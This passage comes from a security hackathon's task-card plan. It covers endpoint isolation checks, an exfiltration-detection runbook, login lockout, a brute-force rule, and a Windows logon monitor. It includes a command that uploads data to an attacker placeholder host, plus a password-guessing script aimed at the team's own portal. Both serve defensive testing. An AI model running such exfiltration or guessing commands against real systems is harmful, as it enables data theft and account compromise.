   - `Test-NetConnection <soc> -Port 8000 -InformationLevel Quiet` -> `True`; `Test-NetConnection 1.1.1.1 -Port 443 -InformationLevel Quiet` -> `False`; `Test-NetConnection <attacker> -Port 9000 -InformationLevel Quiet` -> `False`.
   - The agent stays connected (dashboard/fake backend shows pings continue).
4. **Established connections test:** BEFORE isolating, start a long download or the exfil script to the attacker sink (step 7 command) and check whether bytes keep flowing after `isolate`. Record: "established connection keeps flowing: yes/no". If yes, confirm that `suspend` (step 6) stops it (this is why the rule sends suspend + isolate).
5. **Release:** send `release`. Expected detail `released: Domain=<a> Private=<b> Public=<c>, BVL rules removed`; step-2 table identical to the baseline; `Test-NetConnection 1.1.1.1 -Port 443 -InformationLevel Quiet` -> `True`.
6. **Suspend:** `Start-Process notepad -PassThru | Select Id` -> pid; send `suspend {"pid": <id>}` -> ok; `(Get-Process -Id <id>).Responding` becomes `False`; send `resume` -> responds again. Try `suspend {"pid": 4}` and the pid of `lsass` (`(Get-Process lsass).Id`) -> `ok false`, `refused: critical process`.
7. **Exfil detection:** ATTACKER: `py tools\attack\sink_server.py --port 9000`. DESK-01: `py tools\attack\exfil.py --to http://<attacker>:9000/upload --mb 500`. Expected: within 5 s of the rate passing 2 MB/s the backend receives `net.upload_spike` with the right pid (the pid printed by `exfil.py`), process `python.exe`, `remote_ip` = attacker, `allowlisted false`. Also check the per-process counters while it runs: in a second Python shell, `psutil.Process(<pid>).io_counters()` shows `other_bytes`/`write_bytes` rising; record "per-process counters include network: yes/no" (if no, the connection-only fallback is in use).
8. **Allowlist silence:** run a transfer to an allowlisted destination (`config/allowlist.yaml` SOC address, e.g. `py tools\attack\exfil.py --to http://<soc>:9000/upload` with a sink started on the SOC laptop) -> no `net.upload_spike`.
9. **Failsafe + dead agent:** as in C1.7 HUMAN steps 1-5.
10. **Repeat the cycle isolate -> release 3 times** (and again 3 times on Sunday before 10:00). No laptop may be left isolated: finish with the step-2 command and compare.

### Acceptance criteria (all must pass)
- [ ] Results table posted in the issue/PR: step, expected, observed, pass/fail, for steps 1-10.
- [ ] Detection time of step 7 (seconds from start of the upload to the event): 5 tries listed (pitch metric "Exfil: bytes sent before containment" uses `bytes_total` of the alert in C3.5).
- [ ] Any failing step has a follow-up issue against the owning card.

### How to test without hardware
Not possible (this is the hardware card).

### HUMAN steps (if any)
All of the above.

### Out of scope
Code changes (open issues). Scenario 6 through the backend (C3.5).

### Gotchas
- If the laptop is company-managed and policy changes fail, use a teammate's personal laptop as DESK-01 (role C "When you are blocked").
- Always have `agent\release.ps1` ready in a second elevated window before testing isolation.

### If blocked
No elevation / blocked policy: use another laptop. No internet to probe: use the attacker sink IP as `probe_ip` (`isolate` args `{"probe_ip":"<attacker>"}`).

### Definition of done
No branch/PR (hardware verification card): post the results table as a comment on the issue and close it with `Closes #<issue#>` in the comment, per docs/WORKFLOW.md. 2 lines: "all steps pass / list of failures", "detection times".

---

## C3.5 · Scenario 6 in sim mode: end-to-end runbook
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** M · **Milestone:** C3 · **Hardware:** partly (DESK-01 for suspend/isolate)
**Depends on:** C3.2, C1.12, B1.9, B1.5, B1.6 · **Blocks:** none
**Covers (old IDs):** C3.5 (new ID: role C checkpoint C3 "scenario 6 works in sim mode")
**Read first:** contract §2 (scenario 6), §20 step 6; C3.2 card

### Goal
Prove scenario 6: with the desk empty, an upload spike leads to `alert.exfiltration` (critical, remote), `response.suspend` and `response.isolate`; then the operator releases.

### Files
- Create: none
- Modify: none
- Do NOT touch: B's backend code (report problems to B)

### Interface (exact)
Commands (SOC laptop, `$env:BVL_TOKEN` set; backend in sim mode as in C2.4 steps 1-3; DESK-01 agent connected and elevated):
1. Spare victim process on DESK-01: `Start-Process notepad -PassThru | Select Id` -> `<pid>`.
2. Inject the spike on the SOC laptop (room empty, no `zone.enter`):
   `py tools\inject.py net.upload_spike --host DESK-01 --data "{\"pid\":<pid>,\"process\":\"notepad.exe\",\"exe\":\"C:\\\\Windows\\\\notepad.exe\",\"remote_ip\":\"<attacker>\",\"remote_port\":9000,\"rate_bps\":8000000,\"bytes_total\":52428800,\"allowlisted\":false}"`
3. Events: `curl.exe -s "http://127.0.0.1:8000/api/events?since=0&limit=200" -H "Authorization: Bearer $env:BVL_TOKEN"`.
4. Release: `curl.exe -s -X POST http://127.0.0.1:8000/api/control/release -H "Authorization: Bearer $env:BVL_TOKEN" -H "Content-Type: application/json" -d "{\"host\":\"DESK-01\"}"`.
5. Real run (live): ATTACKER `py tools\attack\sink_server.py --port 9000`; DESK-01 `py tools\attack\exfil.py --to http://<attacker>:9000/upload --mb 500`; do NOT inject anything.

### Steps
1. Steps 1-3 above. Expected events (ts ascending): `net.upload_spike` (with `data.body_check.body == false`), `alert.exfiltration` (severity `critical`, `data.classification == "remote_malware"`, `data.csf == ["PR.DS-02","DE.CM-01","DE.CM-09","DE.AE-03","DE.AE-08"]`, explanation starts "A program (notepad.exe, pid <pid>) on DESK-01 uploaded 52.4 MB to <attacker>:9000"), `response.suspend` (ok true; notepad stops responding), `response.isolate` (ok true).
2. Inject the same spike again within 60 s: no second alert (cooldown).
3. Step 4: `response.release` (ok true); firewall back to the baseline (`Get-NetFirewallProfile | Select Name,DefaultOutboundAction`). `resume` the notepad pid is NOT automatic: from the fake/real backend send `resume` (or `Stop-Process -Id <pid>`).
4. Step 5 (live): expected the same chain driven by the real agent detection within ~5 s; record the `bytes_total` of the alert (pitch metric "bytes sent before containment") for 3 tries; the sink console shows the upload stalling at the suspension.
5. Put a body in the room (`py tools\inject.py zone.enter --zone desk`) and inject again after the cooldown: expected `alert.exfiltration` severity `high`, `classification == "insider"` (no badge ledger issue) — confirms the other branch.

### Acceptance criteria (all must pass)
- [ ] Output of steps 1-5 pasted in the PR/issue comment, matching the expectations above.
- [ ] `bytes_total` of 3 live runs listed.
- [ ] Mismatches filed as issues against B (events/commands) or C (rule/agent).

### How to test without hardware
Steps 1-3 and 5 (sim) need only the SOC laptop plus a connected agent; without an agent expect `response.failed` instead of `response.suspend`/`response.isolate`.

### HUMAN steps (if any)
Observe notepad freeze, the isolated state (DESK-01 browser cannot load a public site), and the sink's stalled rate in the live run. Click **Release** on the dashboard and confirm the internet works again.

### Out of scope
Fixing issues; tuning thresholds (edit `config/rules.yaml` only through the rule owner).

### Gotchas
- Forgetting to release leaves DESK-01 isolated until the failsafe (10 min): keep `agent\release.ps1` handy.
- Quoting: the `--data` JSON needs the escaped quotes shown; in a script use a here-string.

### If blocked
No agent: verify the rule part with `pytest backend/tests/test_rules_c.py -k exfil` and report the missing agent.

### Definition of done
No branch/PR (documentation-only verification card): post the results as a comment on the issue and close it with `Closes #<issue#>` in the comment, per docs/WORKFLOW.md. 2 lines: "scenario 6 sim + live result", "bytes_total numbers".

---

## C2.6 · Portal rate limiting / lockout
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** M · **Milestone:** SUN10 · **Hardware:** no
**Depends on:** C2.2 · **Blocks:** C4.5
**Covers (old IDs):** C2.6
**Read first:** role C C2.6; contract §15 (`bruteforce` block: 5 / 60 s / 300 s)

### Goal
The portal locks out an IP after 5 failed logins in 60 s for 5 minutes; the backend's `BruteforceRule` (C3.3) sees the same failures through `auth.attempt` events.

### Files
- Create: `portal/ratelimit.py`, `portal/tests/test_ratelimit.py`
- Modify: `portal/portal.py` (only the `POST /login` path), `portal/templates/login.html` (message slot already exists)
- Do NOT touch: C2.2's decision logic otherwise

### Interface (exact)
```python
# portal/ratelimit.py
class LoginLimiter:
    def __init__(self, max_failures: int = 5, window_s: float = 60.0, block_s: float = 300.0, clock=time.time) -> None
    def is_blocked(self, ip: str) -> bool
    def record_failure(self, ip: str) -> bool        # returns True if this failure triggered/continues a block
    def reset(self, ip: str) -> None                 # called on a successful (allowed) login
    def retry_after(self, ip: str) -> int             # remaining block seconds (0 if not blocked)
```
Behaviour: failures older than `window_s` are forgotten; reaching `max_failures` inside the window sets `blocked_until = now + block_s`. Only wrong passwords count (not `deny` by the presence check).
In `POST /login`: at the very start, `if limiter.is_blocked(ip)`: respond **429**, header `X-CorpAI-Decision: locked_out`, header `Retry-After: <seconds>`, page `login.html` with message "Too many failed attempts. Try again in <minutes> minutes." — **no password check, no `auth.attempt` event** (blocked requests are not fed to the rule). After a wrong password: `limiter.record_failure(ip)` (the 5th failure itself still answers 401; the 6th request is blocked). On a successful allowed login: `limiter.reset(ip)`. Limiter lives on `app.state.limiter`; thresholds are constants matching `config/rules.yaml` `bruteforce` (`max_failures 5`, `window_s 60`, `block_s 300`); `create_app(..., limiter=None)` accepts an injected one.

### Steps
1. Implement the limiter and wire it into `/login`.
2. Tests: limiter with a manual clock: 4 failures -> not blocked; 5th -> blocked; blocked for 299 s, free at 301 s; failures spread over > 60 s never block (e.g. at t = 0, 20, 40, 70, 90 -> not blocked); per-IP isolation; `reset` clears; `retry_after` values. Portal tests (TestClient + `FakeBackendClient`, wrong password x5): requests 1-5 -> 401, request 6 -> 429 with `Retry-After` and header `locked_out`, backend `auth_check` never called, and the events list has exactly 5 `auth.attempt` events (the 6th is not emitted); even the CORRECT password during the block -> 429; after the clock advances 301 s the correct password works (303 allow); a deny from the presence check does NOT count toward the lockout (5 denies -> still 403).

### Acceptance criteria (all must pass)
- [ ] `pytest portal/tests/test_ratelimit.py -q` → all pass.
- [ ] `pytest portal` (all earlier portal tests) still pass.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
Manual clock injection (`clock=`).

### HUMAN steps (if any)
none

### Out of scope
The backend rule (C3.3). Distributed/persistent lockouts.

### Gotchas
- The 5th wrong password must still be reported to the backend (the rule needs 5 events to alert): the portal block starts only AFTER it.
- Use `request.client.host`; behind a proxy this would be spoofable (honest limit; no proxy in the demo).

### If blocked
none.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "5/60 s -> 5 min lockout", "check blocked requests emit no event".

---

## C3.3 · `BruteforceRule`
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** M · **Milestone:** SUN10 · **Hardware:** no
**Depends on:** C3.4, B1.5 · **Blocks:** C4.5 (live check)
**Covers (old IDs):** C3.3
**Read first:** contract §11.2 (`auth.attempt`), §13, §15 (`bruteforce` block), §24.2; role C C3.3

### Goal
Detect "automated attack": many wrong passwords from one IP in a short window, alert, and deny that IP for a while.

### Files
- Create: `backend/bvl/rules/bruteforce.py`
- Modify: `backend/tests/test_rules_c.py` (append section `# --- BruteforceRule ---`), `backend/bvl/rules/__init__.py` (add **only** the line `("bruteforce", "BruteforceRule"),` to the rule table; B resolves conflicts)
- Do NOT touch: other rules

### Interface (exact)
```python
class BruteforceRule(Rule):
    name = "bruteforce"
    subscribes = ("auth.attempt",)
    def on_event(self, ev, st, ctx) -> None
    def on_auth_check(self, req, st, ctx) -> Decision | None
```
Config (`config/rules.yaml`, already in contract §15): `bruteforce: {max_failures: 5, window_s: 60, block_s: 300}` (code defaults identical).
`on_event`: `d = ev["data"]`; ignore if `d.get("password_ok") is not False`, or `source_ip` empty or `"local"`. Keep `self._fails[ip]` = list of `ev["ts"]` for failures; drop entries older than `ev["ts"] - window_s`; append; if `len >= max_failures`: `self._blocked[ip] = ev["ts"] + block_s` and, if `ctx.cooldown(f"bruteforce:{ip}", block_s)`: `ctx.alert("alert.bruteforce", severity="high", title=f"Brute force from {ip} against {user}" (<=80), explanation=f"{n} wrong passwords for {user} from {ip} within {window_s:g} s. Looks like an automated guessing attack: source blocked for {block_minutes}.", response=f"source IP blocked for {block_minutes}", csf=["PR.AA-03","DE.CM-01","DE.AE-02"], host=None, data={"source_ip":ip,"user":user,"failures":n,"window_s":window_s,"block_s":block_s}, related=<ids of the failure events in the window, kept in a parallel list>)`; `<block_minutes>` = `"5 min"` for 300 s (format: `f"{block_s/60:g} min"` when `block_s % 60 == 0`, else `f"{block_s:g} s"`).
`on_auth_check(req, st, ctx)`: `ip = req.get("source_ip")`; if `self._blocked.get(ip, 0) > ctx.now()`: return `Decision("deny", f"Too many failed logins from {ip}")`; expired entries are deleted; else `None`.

### Steps
1. Implement and register.
2. Tests (`test_bruteforce_*`, FakeCtx): (1) 4 failures from `192.168.43.23` at t=0..3 -> no alert; the 5th -> one alert, `high`, `data.csf == ["PR.AA-03","DE.CM-01","DE.AE-02"]`, explanation `"5 wrong passwords for ana from 192.168.43.23 within 60 s. Looks like an automated guessing attack: source blocked for 5 min."`, `len(related) == 5`; (2) `password_ok: True` events never count (10 of them -> nothing); (3) failures at t=0, 20, 40, 70, 90, 110 (window 60) -> no alert (never 5 within a window); (4) after the 5th failure `auth_check(req from that IP)` -> `Decision("deny")` with reason containing the IP; a different IP -> `None`; at +301 s -> `None`; (5) 7 failures in 10 s -> still ONE alert (cooldown); (6) two IPs counted separately; (7) empty/`"local"` `source_ip` ignored; (8) custom config `{"bruteforce": {"max_failures": 3, "window_s": 10, "block_s": 120}}` -> alert after 3, explanation says `"source blocked for 2 min"`; assert that exact substring.

### Acceptance criteria (all must pass)
- [ ] `pytest backend/tests/test_rules_c.py -q -k bruteforce` → all pass.
- [ ] `python -c "import sys; sys.path.insert(0,'backend'); from bvl.rules.bruteforce import BruteforceRule"` exits 0.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
`FakeCtx.feed` / `auth_check`.

### HUMAN steps (if any)
none (live check with C4.5).

### Out of scope
Portal lockout (C2.6), script (C4.5).

### Gotchas
- Use `ev["ts"]`, never wall clock.
- The portal does not call `/api/auth/check` after a wrong password, so `on_auth_check` matters for other callers (e.g. a correct password from a blocked IP) and keeps the rule honest.
- Memory: prune `self._fails` lists on every event.

### If blocked
none.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "BruteforceRule + tests", "check window sliding and cooldown".

---

## C4.5 · `bruteforce.py` + `small.txt`
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** S · **Milestone:** SUN10 · **Hardware:** no
**Depends on:** C4.1, C2.6 (lockout behaviour), C3.3 (live alert) · **Blocks:** none
**Covers (old IDs):** C4.5 (new ID: `bruteforce.py` row of role C C-4)
**Read first:** role C C-4; C2.6 card

### Goal
The "automated attack" script: a wordlist of quick wrong passwords against the portal, which triggers the lockout and the `alert.bruteforce`.

### Files
- Create: `tools/attack/bruteforce.py`, `tools/attack/small.txt`, `tools/tests/test_bruteforce_script.py`
- Modify: none
- Do NOT touch: other `tools/` files

### Interface (exact)
`tools/attack/small.txt`: exactly 20 lines, each a synthetic placeholder guess of the form `guess-01` through `guess-20` (one per line, zero-padded two digits). None of them equals a demo password (`CorpAI-Demo-Ana-1` / `CorpAI-Demo-Bogdan-1`); that is the point — every guess is meant to fail.
CLI: `py tools\attack\bruteforce.py --portal http://<soc>:8100 --user ana --wordlist tools\attack\small.txt [--delay 0.1]` (`--wordlist` default: `small.txt` next to the script; `--delay` seconds between tries, default 0.1).
Behaviour: `ip = _safety.check_url(portal)`; `_safety.announce(f"try {n} passwords against {portal}/login as user '{user}'", ip)`; for each line in the wordlist (skip blank lines), POST `{portal}/login` with `{"username": user, "password": line}`, `follow_redirects=False`, read `X-CorpAI-Decision` (fallback: status code) exactly as C4.2's table, print `[bruteforce] try <i>/<n> "<password>" -> <DECISION>` (reuse C4.2's decision strings), sleep `delay` between tries. Stop early and print `[bruteforce] stopped: locked out after <i> tries` on the first `locked_out` response (exit 0; that IS the expected outcome: the portal's lockout fired). If every line is tried without a lockout: print `[bruteforce] finished <n> tries, no lockout triggered` and exit 1 (that would mean C2.6 is missing or broken). Connection error: `[bruteforce] connection error: <message>`, exit 1. Refused target: exit 2.
Expected console tail for the demo (lockout after the 5th try):
```
[bruteforce] try 5/20 "guess-05" -> DECISION: WRONG PASSWORD
[bruteforce] stopped: locked out after 5 tries
```

### Steps
1. Write `small.txt` with the 20 placeholder lines.
2. Implement the script, importing `_safety` and reusing the decision-string table from C4.2 (either `import` the mapping function from `remote_login.py` if it is exposed as `tools.attack.remote_login.decision_text(code, header)`, or duplicate the small table — prefer the import to avoid drift; if `remote_login.py` does not expose it yet, duplicate it and note the duplication in the PR).
3. Tests: local stub server (as in C4.2's test) that returns 401/`bad_password` for the first 4 requests then 429/`locked_out` from the 5th onward -> script stops at try 5, exit 0, output contains `locked out after 5 tries`; a server that always returns 401 for all 20 lines -> exit 1, output contains `no lockout triggered`; a public-IP `--portal` -> exit 2, no requests made; the password strings from the wordlist never appear verbatim is not required here (they are synthetic, not secrets) but assert no real demo password is ever sent (read `small.txt` and assert neither demo password string appears in it).

### Acceptance criteria (all must pass)
- [ ] `pytest tools/tests/test_bruteforce_script.py -q` → all pass.
- [ ] `pytest` (whole repo) passes.

### How to test without hardware
Local stub server (as in C4.2).

### HUMAN steps (if any)
Live check (with C2.6 and C3.3 merged): run against the real portal; expected `alert.bruteforce` on the dashboard within the 5th try and the portal's 429 page on the 6th.

### Out of scope
The rule (C3.3) and the lockout (C2.6) themselves — this script only exercises them.

### Gotchas
- `--delay 0.1` keeps 5 tries well inside the 60 s window; do not lower it so much that requests queue oddly on a slow hotspot.
- The wordlist is intentionally synthetic (never a real breached-password list): guardrail-friendly and license-free.

### If blocked
none.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "bruteforce.py + synthetic wordlist", "check it stops at the lockout".

---

## C6.3 · Honest limits answers for the pitch
**Role:** C (Cyber/endpoint) · **Priority:** must · **Size:** S · **Milestone:** SUN10 · **Hardware:** no
**Depends on:** none · **Blocks:** none
**Covers (old IDs):** C6.3
**Read first:** contract §17 ("Honest limits to say out loud if asked"); role C C6.3

### Goal
Have ready, written-down, one-paragraph answers for the questions judges in a cyber track always ask, so nobody improvises badly on stage.

### Files
- Create: `docs/pitch-limits.md`
- Modify: none
- Do NOT touch: any code

### Interface (exact)
`docs/pitch-limits.md`, one `##` heading per question, 2-5 sentences each, covering at minimum (contract §17 + role C C6.3):
1. **TLS** — why the demo runs plain HTTP on an isolated LAN, and what production would add (TLS everywhere, mutual auth for the agent's WebSocket, pinned certs).
2. **Agent tamper-resistance** — the desk agent is a user-mode Python process with no code signing or integrity check in the demo; an attacker with local admin could kill or patch it; production would run it as a signed, tamper-monitored service with EDR-style self-protection.
3. **Single SOC point of failure** — the backend/engine is one process; if it is down, the portal fails closed (good for security, bad for availability) and sensing/alerting stops; production would run redundant backends and a message queue.
4. **What "isolation" means in production** — the demo's "isolation" is a local Windows Firewall policy change on the laptop itself (an attacker with admin on that same laptop could undo it); in production the equivalent action is switch-port shutdown or moving the port to a quarantine VLAN at the network layer, which the endpoint cannot override.
5. **Dashboard token injection** — the `BVL_TOKEN` is injected into the dashboard page (contract §12.1); anyone who can read that page's source can read the token; production would use short-lived session tokens and server-side rendering only for authorized viewers.
6. **No TLS on the agent WebSocket** — plaintext `ws://`; an on-path attacker on the same LAN could in principle intercept the handshake token; mitigated in the demo by using a private, operator-controlled hotspot rather than the venue Wi-Fi.
Each section: 1 short paragraph, plain language (a non-technical judge should follow it), ending with the production fix in one clause.

### Steps
1. Write the six sections.
2. Cross-check each statement against C6.1's findings and C1.5/C1.6's actual behaviour (do not claim something the system does not do).
3. Keep each section short enough to say out loud in 15-20 seconds.

### Acceptance criteria (all must pass)
- [ ] File exists with all six `##` headings (exact topics above, titles may be worded naturally).
- [ ] No section is longer than 5 sentences.
- [ ] Every claim matches what C1.5/C1.6/C2.2/B1.6 actually implement (spot-check against their cards).

### How to test without hardware
Read-through; no code.

### HUMAN steps (if any)
Read it out loud once with a teammate timing it (should total under 2 minutes for all six if asked back-to-back, though normally only 1-2 come up).

### Out of scope
The STRIDE threat model (C6.4, more detail, not for the pitch script).

### Gotchas
- Do not overclaim encryption or signing that does not exist; judges in a cyber track will probe exactly these gaps.
- Keep it to plain language; this is a spoken answer, not a spec.

### If blocked
none.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. 2 lines: "pitch-limits.md, 6 answers", "check nothing overclaims".

---

## C6.5 · Review D's NIST CSF 2.0 mapping
**Role:** C (Cyber/endpoint) · **Priority:** should · **Size:** S · **Milestone:** SUN10 · **Hardware:** no
**Depends on:** D6.1, D6.2 · **Blocks:** none
**Covers (old IDs):** C6.5 (new ID: contract §3 "C reviews §24", role C mission item 7)
**Read first:** contract §24; `backend/bvl/csf.py` (D's file, once it exists); `docs/csf-coverage.md` (D's file)

### Goal
An optional second pair of eyes, after merge, on D's CSF id-to-title mapping and coverage doc, since the ids were "written from memory" per the contract's own warning.

### Files
- Create: none
- Modify: none (comment on D's PR / open issues against `backend/bvl/csf.py` or `docs/csf-coverage.md`; never edit them yourself)
- Do NOT touch: `backend/bvl/csf.py`, `docs/csf-coverage.md`, `backend/bvl/privacy.py`

### Interface (exact)
Checklist to apply against D's `csf.py` `SUBCATEGORIES` dict and `docs/csf-coverage.md`:
1. Every id used anywhere in C's own rules (`PR.AA-03`, `DE.CM-01`, `DE.CM-03`, `DE.CM-09`, `DE.AE-02`, `DE.AE-03`, `DE.AE-08`, `PR.DS-02`, `RS.MI-01`) is present in `SUBCATEGORIES` with a title that matches the official NIST CSF 2.0 Core (CSWP 29, Feb 2024) — verify each one against the official framework (do not trust memory, same instruction the contract gives D).
2. No id used by C is missing or misspelled (compare byte-for-byte against the tag table in contract §24.2 for the `alert.login_no_body`/`alert.unlock_no_body`, `alert.bruteforce`, `alert.exfiltration` rows).
3. `bvl.csf.check(ids)` (D6.2) actually raises on an unknown id — write a quick throwaway check, do not add a test file (D owns that test).
4. `docs/csf-coverage.md` lists C's three rules with the rule file path, the ids and a one-line "how tested" note (it may currently say "not yet filled" for C — note that as a finding, not a blocker).

### Steps
1. Read `backend/bvl/csf.py` and `docs/csf-coverage.md` once D6.2/D6.4 land.
2. Check each id from the list above against the official source; note mismatches.
3. Post findings as PR review comments on D's PR, or as GitHub issues against D6.1/D6.2/D6.4 (`gh issue create --label role:D`), one per mismatch.
4. If everything checks out, leave a short comment confirming which ids were checked. D's PRs never wait for this review.

### Acceptance criteria (all must pass)
- [ ] Every id from the checklist above is confirmed correct or has an open issue.
- [ ] A comment exists (on D's PR or issue) listing what was checked.
- [ ] `pytest` (whole repo) passes (no code changed by this card).

### How to test without hardware
Documentation review only.

### HUMAN steps (if any)
none

### Out of scope
Fixing D's ids yourself (not your file). D's remaining rules' ids (badge/USB/radio): review if time allows, not required by this card.

### If blocked
If D's `csf.py` is not ready by SUN10 minus a day, do the review against the tag table in contract §24.2 directly and flag it as "pending D6.1/D6.2" in the issue.

### Definition of done
Follow docs/WORKFLOW.md: worktree `../wt/<ID>`, branch `<issue#>-<ID>-<slug>`, local checks green, PR with `Closes #<issue#>`, squash merge. (This card reviews another role's file: "PR" here may be a comment-only review; still close the issue with `Closes #<issue#>` once posted.) 2 lines: "CSF review of C's ids", "list of findings or none".

---

## C1.10 · Real Windows Security log reader
**Role:** C (Cyber/endpoint) · **Priority:** stretch · **Size:** M · **Milestone:** SUN10 · **Hardware:** partly (HUMAN on DESK-01, needs elevation + audit policy)
**Depends on:** C1.3, C3.1 · **Blocks:** none
**Covers (old IDs):** C1.10 (+ feeding Login-vs-Body from the Windows log)
**Read first:** contract §11.2 (`auth.attempt` incl. `event_id`/`logon_type`, `auth.lock`, `auth.unlock`, `alert.login_no_body`); role C C1.10; card C3.1

### Goal
A real RDP/password logon (event ID 4624/4625) and the matching lock/unlock audit events (4800/4801) show up on the Logs vs Body tab, **and** `LoginVsBodyRule` acts on them: a successful Windows logon (RDP included) to an empty desk raises `alert.login_no_body` and locks the desk, even outside the portal.

### Files
- Create: `agent/winlog.py`, `agent/tests/test_winlog.py`
- Modify: `agent/desk_agent.py` (only `build_agent`: add a ticker when `cfg["windows_security_log"]` is true), `backend/bvl/rules/login_vs_body.py` (add the `auth.attempt` branch below), `backend/tests/test_rules_c.py` (append section `# --- LoginVsBodyRule: windows logons ---`)
- Do NOT touch: anything else

### Interface (exact)
```python
# agent/winlog.py
EVENT_IDS = (4624, 4625, 4800, 4801)
INTERACTIVE_LOGON_TYPES = {2, 7, 10, 11}     # 2=interactive,7=unlock,10=RDP,11=cached
def read_new_security_events(last_record_id: int | None) -> tuple[list[dict], int | None]
    # Windows: uses pywin32 win32evtlog (OpenEventLog/ReadEventLog on "Security") OR subprocess powershell
    #   Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624,4625,4800,4801} -MaxEvents 200 | ... | ConvertTo-Json
    # returns events strictly newer than last_record_id (by RecordId), oldest first, and the new highest RecordId seen (None if no events / non-Windows)
    # each dict: {"event_id": int, "record_id": int, "time_created": float, "logon_type": int | None, "target_user": str | None}
    # non-Windows or access-denied: returns ([], last_record_id) and logs once per process (not every tick)
class WinSecurityLogMonitor:
    def __init__(self, host: str, user: str, emit, reader=read_new_security_events) -> None
    def tick(self) -> None       # every 2.0 s
```
Mapping (`tick()`, for each new event in order):
- `4625` -> `emit({"type":"auth.attempt","severity":"low","title":f"Windows logon failed for {target_user or '?'}","data":{"user":target_user,"source_ip":None,"kind":"windows","password_ok":False,"event_id":4625,"logon_type":logon_type}})`.
- `4624` with `logon_type in INTERACTIVE_LOGON_TYPES` -> `emit({"type":"auth.attempt","severity":"info","title":f"Windows logon for {target_user}" + (" (RDP)" if logon_type==10 else ""),"data":{"user":target_user,"source_ip":None,"kind":"windows","password_ok":True,"event_id":4624,"logon_type":logon_type}})`. `logon_type` not in the set -> ignore (e.g. type 3 network/service logons are noise here).
- `4800`/`4801` -> ignored by this monitor UNLESS `agent.yaml` sets `windows_security_log: true` AND the "Other Logon/Logoff Events" audit subcategory is enabled (verified by the HUMAN step, not by code): then `4800` -> `emit auth.lock {"user":user,"by":"user","event_id":4800}` style event ONLY as a confirmation log (severity `info`, title `"Windows audit confirms lock"`), never replacing C1.3's own `auth.lock`/`auth.unlock` (both may fire; the dashboard shows both, that is acceptable duplication, documented here).
`build_agent`: `if cfg.get("windows_security_log"): wlm = WinSecurityLogMonitor(cfg["host"], cfg["user"], agent.emit); agent.add_ticker("winlog", wlm.tick, 2.0)`.

**Feeding Login-vs-Body** (`backend/bvl/rules/login_vs_body.py`): `subscribes = ("auth.unlock", "auth.attempt")`. In `on_event`, for `auth.attempt` with `data.kind == "windows"` and `data.password_ok is True`: `host = ev["host"]`, `zone = bindings.zone_for_host(host)`; if `zone` is None or not `presence_available(st)` → return. If `not st.body_in(zone)`: put it in the same `self._pending[host]` grace mechanism as `auth.unlock` (first one wins), tagged `kind="windows_logon"` with `user`, `logon_type`. In `on_tick`, when a pending `windows_logon` entry outlives `unlock_grace_s` with still no body: if `ctx.cooldown(f"login_no_body:{user}", cooldown_s)`: `ctx.alert("alert.login_no_body", severity="high", title=f"Windows logon for {user} on {host} with nobody at the desk", explanation=f"{Name} logged on to {host} through Windows" + (" remote desktop" if logon_type == 10 else "") + f" while nobody was at the desk. Treating it as stolen credentials: {host} locked." (drop the last sentence's \"locked\" part when `lock_on_deny` is false), response=f"{host} locked" or "alert only", csf=["PR.AA-03","DE.CM-03","DE.AE-03"], zone=zone, host=host, data={"user": user, "kind": "windows", "logon_type": logon_type}, related=[ev_id])` + `ctx.command(host, "lock", reason="windows logon without a body")` when `lock_on_deny`. The logon already happened (the agent only reads the log), so the response is containment (lock), not a deny. Failed logons (`password_ok False`) are left to `BruteforceRule`.

### Steps
1. Implement `read_new_security_events` using `subprocess` + PowerShell `Get-WinEvent` (avoid the pywin32 dependency to keep `agent/requirements.txt` small; if pywin32 is already a dependency elsewhere, note it and use it instead — do not add it just for this card without checking with the team). `ConvertTo-Json` output per event: `RecordId`, `Id`, `TimeCreated` (ISO string, parse with `datetime.fromisoformat` into epoch seconds), and `Message` or `Properties` for `TargetUserName`/`LogonType` (the exact property index/name differs by event id and Windows version: **verify on the installed version** before relying on an index, per the contract's "verify against installed version" rule; prefer parsing the templated `Message` text with a small regex over trusting a fixed `Properties[n]` index, since the array layout is undocumented and varies).
2. Implement `WinSecurityLogMonitor.tick`.
3. Tests with a fake `reader` returning canned event lists across ticks: (a) a 4625 produces one `auth.attempt` with `password_ok False`, `data.event_id == 4625`; (b) a 4624 with `logon_type 10` produces `auth.attempt password_ok True`, title contains "(RDP)"; (c) `logon_type 3` -> nothing; (d) events are not re-emitted on the next tick when `reader` returns the same `last_record_id` with no new events; (e) non-Windows (fake reader simulating it) -> `tick()` never raises, no events; (f) `windows_security_log: false` in config -> `build_agent` does not create the ticker at all (assert `"winlog" not in agent._tickers` or equivalent introspection you add for the test only); (g) emitted `auth.attempt` events carry `data.logon_type`.
   Rule tests (`test_rules_c.py`, FakeCtx/FakeState): (h) `auth.attempt {kind:"windows", password_ok:True, logon_type:10}` on DESK-01, desk empty: tick at 1.0 -> nothing, tick at 2.5 -> one `alert.login_no_body` (high, explanation contains "remote desktop") + one lock command; (i) same with a body at the desk -> nothing; (j) `password_ok False` -> nothing; (k) sensing `blinded` -> nothing; (l) `kind:"web"` attempt -> ignored by this branch.
4. Windows-only test (`skipif`): `read_new_security_events(None)` runs without raising when NOT elevated too (expect `([], None)` gracefully, not a crash) — only assert "does not raise"; do not assert elevated behaviour in CI.

### Acceptance criteria (all must pass)
- [ ] `pytest agent/tests/test_winlog.py -q` → all pass (a-g); `pytest backend/tests/test_rules_c.py -q` → all pass (h-l and the existing C3.1 cases).
- [ ] `python -c "import sys; sys.path.insert(0,'agent'); import winlog"` exits 0 on Linux.
